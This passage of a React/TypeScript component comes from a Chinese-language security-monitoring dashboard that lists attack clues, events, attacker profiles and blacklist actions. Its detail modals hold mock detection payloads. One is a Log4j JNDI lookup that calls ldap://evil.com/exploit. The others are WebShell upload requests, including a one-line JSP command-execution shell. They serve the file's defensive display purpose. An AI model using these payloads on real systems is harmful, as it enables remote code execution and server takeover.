                            type: 'smoothstep', // 使用 smoothstep 确保横平竖直
                            animated: true,
                        });
                    }
                }
            });
        }

        // 攻击事件节点（父节点居中于子节点）
        nodes.push({
            id: 'events-parent',
            type: 'expandable',
            position: { x: 300, y: eventsParentY },
            data: {
                label: `攻击事件 (${eventsData.length})`,
                level: 1,
                isExpanded: expandedNodes.has('events-parent'),
                children: eventsData,
                onToggle: () => toggleNode('events-parent'),
            },
        });

        edges.push({
            id: 'e-attack-events',
            source: 'attack-ip',
            target: 'events-parent',
            animated: true,
        });

        // 如果攻击事件展开，显示子节点
        if (expandedNodes.has('events-parent')) {
            eventsData.forEach((event, index) => {
                const isWebShell = event.name === 'WebShell攻击';
                nodes.push({
                    id: `event-${index}`,
                    type: 'expandable',
                    position: { x: 600, y: eventsChildrenYs[index] },
                    data: {
                        label: `${event.name} (${event.count})`,
                        level: 2,
                        bgColor: isWebShell ? '#f0f0f0' : '#fff',
                        isExpanded: false,
                        children: [],
                    },
                });

                edges.push({
                    id: `e-events-${index}`,
                    source: 'events-parent',
                    target: `event-${index}`,
                    animated: true,
                });
            });
        }

        return { nodes, edges };
    }, [expandedNodes, toggleNode, selectedClue]);

    const levelConfig = {
        high: { color: '#f5222d', label: '高' },
        medium: { color: '#faad14', label: '中' },
        low: { color: '#52c41a', label: '低' },
    };

    const levelPriority = { high: 3, medium: 2, low: 1 };

    const columns: ColumnsType<AttackClueRecord> = [
        {
            title: '最近攻击时间',
            dataIndex: 'lastAttackTime',
            key: 'lastAttackTime',
            width: 180,
            sorter: (a, b) => dayjs(a.lastAttackTime).unix() - dayjs(b.lastAttackTime).unix(),
        },
        {
            title: '线索等级',
            dataIndex: 'level',
            key: 'level',
            width: 120,
            sorter: (a, b) => levelPriority[a.level] - levelPriority[b.level],
            render: (level: 'high' | 'medium' | 'low') => (
                <div style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
                    <RiAedFill size={24} color={levelConfig[level].color} />
                    <span style={{ color: levelConfig[level].color }}>{levelConfig[level].label}</span>
                </div>
            ),
        },
        {
            title: '攻击线索',
            dataIndex: 'clueName',
            key: 'clueName',
            ellipsis: true,
            render: (text, record) => (
                <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
                    <Typography.Text>{text}</Typography.Text>
                    <div style={{ display: 'flex', gap: '4px', flexWrap: 'wrap' }}>
                        {record.tags.map((tag, index) => (
                            <Tag key={index} color="geekblue" bordered={false}>
                                {tag}
                            </Tag>
                        ))}
                    </div>
                </div>
            ),
        },
        {
            title: '攻击IP',
            dataIndex: 'attackIp',
            key: 'attackIp',
            render: (ip, record) => (
                <Typography.Text>
                    {ip}(共{record.attackIpCount}个)
                </Typography.Text>
            ),
        },
        {
            title: '被攻击IP',
            dataIndex: 'targetIp',
            key: 'targetIp',
            render: (ip, record) => (
                <Typography.Text>
                    {ip}(共{record.targetIpCount}个)
                </Typography.Text>
            ),
        },
        {
            title: '攻击次数',
            dataIndex: 'attackCount',
            key: 'attackCount',
            width: 120,
            sorter: (a, b) => a.attackCount - b.attackCount,
            render: (count) => (
                <Typography.Text>
                    {count.toLocaleString()}
                </Typography.Text>
            ),
        },
        {
            title: '操作',
            key: 'operation',
            fixed: 'right',
            width: 100,
            render: (_, record) => (
                <Button type="link" size="small" onClick={() => handleDetailClick(record)}>
                    详情
                </Button>
            ),
        },
    ];

    const eventColumns: ColumnsType<AttackEventRecord> = [
        {
            title: '最近攻击时间',
            dataIndex: 'lastAttackTime',
            key: 'lastAttackTime',
            width: 180,
            sorter: (a, b) => dayjs(a.lastAttackTime).unix() - dayjs(b.lastAttackTime).unix(),
        },
        {
            title: '事件等级',
            dataIndex: 'level',
            key: 'level',
            width: 120,
            sorter: (a, b) => levelPriority[a.level] - levelPriority[b.level],
            render: (level: 'high' | 'medium' | 'low') => (
                <div style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
                    <RiAedFill size={24} color={levelConfig[level].color} />
                    <span style={{ color: levelConfig[level].color }}>{levelConfig[level].label}</span>
                </div>
            ),
        },
        {
            title: '攻击事件',
            dataIndex: 'eventName',
            key: 'eventName',
            ellipsis: true,
            render: (text, record) => (
                <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
                    <Typography.Text>{text}</Typography.Text>
                    <div style={{ display: 'flex', gap: '4px', flexWrap: 'wrap' }}>
                        {record.tags.map((tag, index) => (
                            <Tag key={index} color="geekblue" bordered={false}>
                                {tag}
                            </Tag>
                        ))}
                    </div>
                </div>
            ),
        },
        {
            title: '攻击IP',
            dataIndex: 'attackIp',
            key: 'attackIp',
            render: (ip, record) => (
                <Typography.Text>
                    {ip}(共{record.attackIpCount}个)
                </Typography.Text>
            ),
        },
        {
            title: '被攻击IP',
            dataIndex: 'targetIp',
            key: 'targetIp',
            render: (ip, record) => (
                <Typography.Text>
                    {ip}(共{record.targetIpCount}个)
                </Typography.Text>
            ),
        },
        {
            title: '攻击次数',
            dataIndex: 'attackCount',
            key: 'attackCount',
            width: 120,
            sorter: (a, b) => a.attackCount - b.attackCount,
            render: (count) => (
                <Typography.Text>
                    {count.toLocaleString()}
                </Typography.Text>
            ),
        },
        {
            title: '操作',
            key: 'operation',
            fixed: 'right',
            width: 100,
            render: (_, record) => (
                <Button type="link" size="small" onClick={() => handleDetailClick(record)}>
                    详情
                </Button>
            ),
        },
    ];

    // 抽屉内表格列定义
    const detailColumns: ColumnsType<DetailRecord> = [
        {
            title: '攻击IP',
            dataIndex: 'attackIp',
            key: 'attackIp',
        },
        {
            title: '被攻击IP',
            dataIndex: 'targetIp',
            key: 'targetIp',
            render: (ip, record) => (
                <Typography.Text>
                    {ip}(共{record.targetIpCount}个)
                </Typography.Text>
            ),
        },
        {
            title: '最近攻击时间',
            dataIndex: 'lastAttackTime',
            key: 'lastAttackTime',
            sorter: (a, b) => dayjs(a.lastAttackTime).unix() - dayjs(b.lastAttackTime).unix(),
        },
        {
            title: '操作',
            key: 'operation',
            width: 200,
            render: () => (
                <div style={{ display: 'flex', gap: '8px' }}>
                    <Button type="link" size="small" style={{ padding: 0 }}>
                        加黑
                    </Button>
                    <Button type="link" size="small" style={{ padding: 0 }}>
                        加白
                    </Button>
                    <Button type="link" size="small" style={{ padding: 0 }}>
                        处置完成
                    </Button>
                </div>
            ),
        },
    ];

    // 被攻击IP表格列定义
    const attackedIpColumns: ColumnsType<AttackedIpDetailRecord> = [
        {
            title: '被攻击IP',
            dataIndex: 'targetIp',
            key: 'targetIp',
            width: 180,
            render: (ip, record) => (
                <Typography.Text>
                    {ip}{record.behaviorType === '持续攻击' && record.attackTimes ? `(${record.attackTimes}次)` : ''}
                </Typography.Text>
            ),
        },
        {
            title: '防护资产类型',
            dataIndex: 'assetType',
            key: 'assetType',
            width: 150,
        },
        {
            title: '行为类型',
            dataIndex: 'behaviorType',
            key: 'behaviorType',
            width: 120,
        },
        {
            title: '攻击时间',
            dataIndex: 'attackTime',
            key: 'attackTime',
            width: 180,
            sorter: (a, b) => dayjs(a.attackTime).unix() - dayjs(b.attackTime).unix(),
        },
        {
            title: '详情',
            key: 'detail',
            width: 80,
            render: (_, record) => (
                <Button
                    type="link"
                    size="small"
                    onClick={() => {
                        setSelectedAttackedIp(record);
                        setAttackDetailModalOpen(true);
                    }}
                >
                    详情
                </Button>
            ),
        },
    ];

    // 高亮payload中的命中规则
    const renderPayloadWithHighlight = (payload: string, highlightPart: string) => {
        const parts = payload.split(highlightPart);
        if (parts.length === 1) {
            return <Typography.Text code style={{ wordBreak: 'break-all' }}>{payload}</Typography.Text>;
        }
        return (
            <Typography.Text code style={{ wordBreak: 'break-all' }}>
                {parts[0]}
                <span style={{ backgroundColor: '#fff566', color: '#000' }}>{highlightPart}</span>
                {parts[1]}
            </Typography.Text>
        );
    };

    // 单次攻击详情弹窗内容
    const renderSingleAttackDetail = () => {
        const mockPayload = `POST /ui/sfpagent/vmware-log4j-jndi.jsp HTTP/1.1\nHost: 192.168.1.100\nContent-Type: application/x-www-form-urlencoded\n\ncmd=\${jndi:ldap://evil.com/exploit}`;
        const highlightRule = `\${jndi:ldap://evil.com/exploit}`;

        return (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '16px' }}>
                <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                    <Typography.Text strong style={{ width: '80px' }}>威胁等级：</Typography.Text>
                    <Tag color="red">高危</Tag>
                </div>
                <div style={{ display: 'flex', gap: '8px' }}>
                    <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>行为描述：</Typography.Text>
                    <Typography.Text>VMware vCenter Server 任意文件上传漏洞（CVE-2021-22005）</Typography.Text>
                </div>
                <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                    <Typography.Text strong style={{ width: '80px' }}>攻击结果：</Typography.Text>
                    <Tag color="magenta">成功</Tag>
                </div>
                <div style={{ display: 'flex', gap: '8px' }}>
                    <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>攻击危害：</Typography.Text>
                    <Typography.Text>
                        该攻击方式疑似用户系统存在Webshell上传利用点或Webshell连接尝试，攻击者根据当前系统暴露的业务进行Webshell连接尝试或者Webshell上传操作获取主机权限，存在高风险性
                    </Typography.Text>
                </div>
                <div style={{ display: 'flex', gap: '8px' }}>
                    <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>Payload：</Typography.Text>
                    <div style={{ flex: 1, background: '#f5f5f5', padding: '12px', borderRadius: '4px' }}>
                        {renderPayloadWithHighlight(mockPayload, highlightRule)}
                    </div>
                </div>
            </div>
        );
    };

    // 持续攻击详情弹窗内容
    const renderContinuousAttackDetail = () => {
        // 模拟WebShell攻击场景：前两次失败，第三次成功
        const attackLogs = [
            {
                time: dayjs().subtract(2, 'hour').format('YYYY-MM-DD HH:mm:ss'),
                stage: '初始探测',
                level: '中危',
                levelColor: 'orange',
                description: 'WebShell上传尝试 - test.jsp',
                result: '失败',
                resultColor: 'default',
                harm: '攻击者尝试通过文件上传接口上传WebShell文件，被WAF拦截',
                payload: `POST /upload/file HTTP/1.1\nHost: 192.168.1.100\nContent-Type: multipart/form-data\n\nfilename="test.jsp"\n<%@ page import="java.io.*" %>`,
                highlightRule: `<%@ page import="java.io.*" %>`,
            },
            {
                time: dayjs().subtract(1, 'hour').format('YYYY-MM-DD HH:mm:ss'),
                stage: '绕过尝试',
                level: '高危',
                levelColor: 'red',
                description: 'WebShell上传尝试 - shell.jspx',
                result: '失败',
                resultColor: 'default',
                harm: '攻击者修改文件后缀名尝试绕过检测，使用jspx后缀，被安全规则识别拦截',
                payload: `POST /upload/file HTTP/1.1\nHost: 192.168.1.100\nContent-Type: multipart/form-data\n\nfilename="shell.jspx"\n<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page">`,
                highlightRule: `<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page">`,
            },
            {
                time: dayjs().subtract(10, 'minute').format('YYYY-MM-DD HH:mm:ss'),
                stage: '攻击成功',
                level: '高危',
                levelColor: 'red',
                description: 'WebShell上传成功 - images.jsp',
                result: '成功',
                resultColor: 'magenta',
                harm: '攻击者通过图片目录成功上传WebShell，获取服务器控制权限，存在严重安全风险',
                payload: `POST /images/upload HTTP/1.1\nHost: 192.168.1.100\nContent-Type: multipart/form-data\n\nfilename="images.jsp"\n<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>`,
                highlightRule: `<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>`,
            },
        ];

        return (
            <Timeline
                items={attackLogs.map((log, index) => ({
                    color: log.levelColor === 'orange' ? '#faad14' : (log.levelColor === 'red' ? '#f5222d' : '#1677ff'),
                    children: (
                        <div style={{ marginBottom: index === attackLogs.length - 1 ? 0 : 20 }}>
                            <div style={{ marginBottom: '12px' }}>
                                <Typography.Text strong style={{ marginRight: '12px' }}>{log.stage}</Typography.Text>
                                <Typography.Text type="secondary" style={{ fontSize: '12px' }}>{log.time}</Typography.Text>
                            </div>
                            <Card
                                bordered={true}
                                style={{ boxShadow: 'none' }}
                                styles={{ body: { padding: '16px' } }}
                            >
                                <div style={{ display: 'flex', flexDirection: 'column', gap: '16px' }}>
                                    <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                                        <Typography.Text strong style={{ width: '80px' }}>威胁等级：</Typography.Text>
                                        <Tag color={log.levelColor}>{log.level}</Tag>
                                    </div>
                                    <div style={{ display: 'flex', gap: '8px' }}>
                                        <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>行为描述：</Typography.Text>
                                        <Typography.Text>{log.description}</Typography.Text>
                                    </div>
                                    <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                                        <Typography.Text strong style={{ width: '80px' }}>攻击结果：</Typography.Text>
                                        <Tag color={log.resultColor}>{log.result}</Tag>
                                    </div>
                                    <div style={{ display: 'flex', gap: '8px' }}>
                                        <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>攻击危害：</Typography.Text>
                                        <Typography.Text>{log.harm}</Typography.Text>
                                    </div>
                                    <div style={{ display: 'flex', gap: '8px' }}>
                                        <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>Payload：</Typography.Text>
                                        <div style={{ flex: 1, background: '#f5f5f5', padding: '12px', borderRadius: '4px' }}>
                                            {renderPayloadWithHighlight(log.payload, log.highlightRule)}
                                        </div>
                                    </div>
                                </div>
                            </Card>
                        </div>
                    ),
                }))}
            />
        );
    };

    // 展开行内容
    const expandedRowRender = (record: DetailRecord) => {
        const { nodes, edges } = getFlowData(record.attackIp);
        const { attackNodes, attackEdges } = getAttackPortraitData(record.attackIp);

        return (
            <>
                <div style={{ padding: '16px', background: '#fafafa', borderRadius: '6px', marginBottom: '16px', border: '1px solid #f0f0f0' }}>
                    <Typography.Paragraph style={{ marginBottom: '8px' }}>
                        <Typography.Text strong>{record.attackIp}</Typography.Text> 根据情报显示，此IP处于<Typography.Text strong> 持续活跃期</Typography.Text> ，近期攻击过<Typography.Text strong> 中****院、北****司 </Typography.Text>等单位组织，常见的攻击手法包括但不限于<Typography.Text strong> SQL注入、钓鱼 </Typography.Text>等，偏好的攻击行业包括<Typography.Text strong> 航天、能源 </Typography.Text>等，历史上关联过<Typography.Text strong> 海莲花 </Typography.Text>组织。
                    </Typography.Paragraph>
                    <Typography.Paragraph style={{ marginBottom: '8px' }}>
                        此IP最近攻击我方资产共计<Typography.Text strong style={{ color: '#ff4d4f' }}> 1023 </Typography.Text>次，其攻击行为偏好<Typography.Text strong> 命令注入，反序列化漏洞 </Typography.Text>等。均已被<Typography.Text strong style={{ color: '#ff4d4f' }}> K01发现并证实 </Typography.Text>，且提供完整的证据链信息。
                    </Typography.Paragraph>
                    <Typography.Paragraph style={{ marginBottom: 0 }}>
                        针对<Typography.Text strong> {record.attackIp} </Typography.Text>建议处置为加入黑名单，建议时间为<Typography.Text strong style={{ color: '#ff4d4f' }}> 1个月 </Typography.Text>。
                    </Typography.Paragraph>
                </div >
                <Tabs
                    defaultActiveKey="1"
                    destroyInactiveTabPane
                    items={[
                        {
                            key: '1',
                            label: '被攻击IP',
                            children: (
                                <div style={{ background: '#fff', padding: '16px', borderRadius: '6px' }}>
                                    <Table
                                        columns={attackedIpColumns}
                                        dataSource={mockAttackedIpData}
                                        pagination={false}
                                        style={{
                                            background: '#fff',
                                        }}
                                        expandable={{
                                            expandedRowRender: (record: AttackedIpDetailRecord) => {
                                                const attackIp = selectedClue?.attackIp || '未知IP';
                                                const clueName = selectedClue && 'clueName' in selectedClue
                                                    ? selectedClue.clueName
                                                    : (selectedClue as any)?.eventName || '未知攻击';
                                                const isContinuous = record.behaviorType === '持续攻击' && record.attackTimes;
                                                return (
                                                    <div style={{ padding: '8px 0', lineHeight: '1.8' }}>
                                                        <Typography.Text>
                                                            <Typography.Text strong > {attackIp} </Typography.Text>
                                                            在
                                                            <Typography.Text strong> {record.attackTime} </Typography.Text>
                                                            尝试对
                                                            <Typography.Text strong> {record.targetIp} </Typography.Text>
                                                            进行
                                                            <Typography.Text strong style={{ color: '#ff4d4f' }}> {clueName} </Typography.Text>
                                                            攻击，{isContinuous && <span style={{ color: '#ff4d4f', fontWeight: '600' }}>持续{record.attackTimes}次</span>}并且<span style={{ color: '#ff4d4f', fontWeight: '600' }}>攻击成功</span>，已有明确证据表明。可结合攻击者画像和关联分析作进一步处置，建议对该攻击者进行封禁加黑。
                                                        </Typography.Text>
                                                    </div>
                                                );
                                            },
                                        }}
                                    />
                                </div>
                            ),
                        },
                        {
                            key: '2',
                            label: '关联分析',
                            children: (
                                <div style={{ height: '400px', width: '100%', position: 'relative' }}>
                                    <ReactFlow
                                        nodes={nodes}
                                        edges={edges}
                                        nodeTypes={nodeTypes}
                                        fitView
                                        minZoom={0.5}
                                        maxZoom={1.5}
                                        defaultEdgeOptions={{
                                            type: 'smoothstep',
                                            animated: true,
                                            style: {
                                                stroke: '#b1b1b7',
                                                strokeWidth: 1,
                                                strokeDasharray: '5 5',
                                            },
                                            markerEnd: { type: MarkerType.ArrowClosed, color: '#b1b1b7' },
                                        }}
                                        proOptions={{ hideAttribution: true }}
                                    >
                                        <Background />
                                        <Controls showInteractive={false} />
                                    </ReactFlow>
                                    <style>
                                        {`
                                        .react-flow__attribution {
                                            display: none !important;
                                        }
                                    `}
                                    </style>
                                </div>
                            ),
                        },
                        {
                            key: '3',
                            label: '攻击者画像',
                            children: (
                                <div style={{ borderRadius: '6px' }}>
                                    <style dangerouslySetInnerHTML={{ __html: attackPortraitStyles }} />
                                    <div style={{
                                        width: '100%',
                                        height: portraitExpandedSubNodes.size > 0 ? '900px' : (portraitExpandedNodes.size > 0 ? '750px' : '550px'),
                                        transition: 'height 0.3s ease'
                                    }} className="attack-portrait-flow">
                                        <ReactFlow
                                            nodes={attackNodes}
                                            edges={attackEdges}
                                            nodeTypes={nodeTypes}
                                            onNodeClick={(_event, node) => {
                                                if (['target', 'method', 'industry', 'port'].includes(node.id)) {
                                                    handlePortraitNodeClick(node.id);
                                                } else if (node.id.startsWith('method-') && !node.id.includes('-1-')) {
                                                    handlePortraitSubNodeClick(node.id);
                                                }
                                            }}
                                            fitView
                                            fitViewOptions={{ padding: 0.2 }}
                                            zoomOnScroll={false}
                                            nodesDraggable={false}
                                            nodesConnectable={false}
                                        >
                                            <Controls showZoom={true} showFitView={true} showInteractive={false} />
                                            <Background />
                                        </ReactFlow>
                                    </div>
                                </div>
                            ),
                        },
                    ]}
                />
            </>
        );
    };

    const contentList: Record<string, React.ReactNode> = {
        clues: (
            <Table
                columns={columns}
                dataSource={mockData}
                pagination={{
                    showSizeChanger: true,
                    showQuickJumper: true,
                    showTotal: (total) => `共 ${total} 条线索`,
                }}
            />
        ),
        events: (
            <Table
                columns={eventColumns}
                dataSource={mockEventData}
                pagination={{
                    showSizeChanger: true,
                    showQuickJumper: true,
                    showTotal: (total) => `共 ${total} 条事件`,
                }}
            />
        ),
    };

    return (
        <>
            <style>
                {`
                    .custom-modal-scrollbar .ant-modal-body::-webkit-scrollbar {
                        width: 6px;
                        transition: all 0.3s;
                    }
                    .custom-modal-scrollbar .ant-modal-body::-webkit-scrollbar-track {
                        background: transparent;
                    }
                    .custom-modal-scrollbar .ant-modal-body::-webkit-scrollbar-thumb {
                        background: transparent;
                        border-radius: 3px;
                    }
                    .custom-modal-scrollbar .ant-modal-body:hover::-webkit-scrollbar-thumb {
                        background: rgba(0, 0, 0, 0.15);
                    }
                    .custom-modal-scrollbar .ant-modal-body::-webkit-scrollbar-thumb:hover {
                        background: rgba(0, 0, 0, 0.3);
                    }
                `}
            </style>
            <Card
                bordered={false}
                tabList={tabList}
                activeTabKey={activeTabKey}
                onTabChange={(key) => setActiveTabKey(key)}
                tabProps={{ size: 'large' }}
            >
                {contentList[activeTabKey]}
            </Card>

            <Drawer
                title={selectedClue ? ('clueName' in selectedClue ? selectedClue.clueName : (selectedClue as any).eventName) : '详情'}
                placement="right"
                width={1000}
                open={drawerOpen}
                onClose={() => setDrawerOpen(false)}
            >
                <Table
                    columns={detailColumns}
                    dataSource={mockDetailData}
                    pagination={false}
                    expandable={{
                        expandedRowRender,
                        defaultExpandAllRows: false,
                    }}
                />
            </Drawer>

            <Modal
                title={selectedAttackedIp ? `攻击详情 - ${selectedAttackedIp.targetIp}` : '攻击详情'}
                open={attackDetailModalOpen}
                onCancel={() => setAttackDetailModalOpen(false)}
                footer={null}
                width={700}
                centered
                zIndex={1100}
                rootClassName="custom-modal-scrollbar"
                styles={{
                    body: {
                        maxHeight: '600px',
                        overflowY: 'auto',
                        overflowX: 'hidden',
                        paddingRight: '10px'
                    }
                }}
            >
                {selectedAttackedIp?.behaviorType === '单次攻击' && (
                    <Card
                        bordered={true}
                        style={{ marginTop: '16px', boxShadow: 'none' }}
                        styles={{ body: { padding: '16px' } }}
                    >
                        {renderSingleAttackDetail()}
                    </Card>
                )}
                {selectedAttackedIp?.behaviorType === '持续攻击' && (
                    <div style={{ marginTop: '16px' }}>
                        {renderContinuousAttackDetail()}
                    </div>
                )}
            </Modal>
        </>
    );
};

export default AttackClues;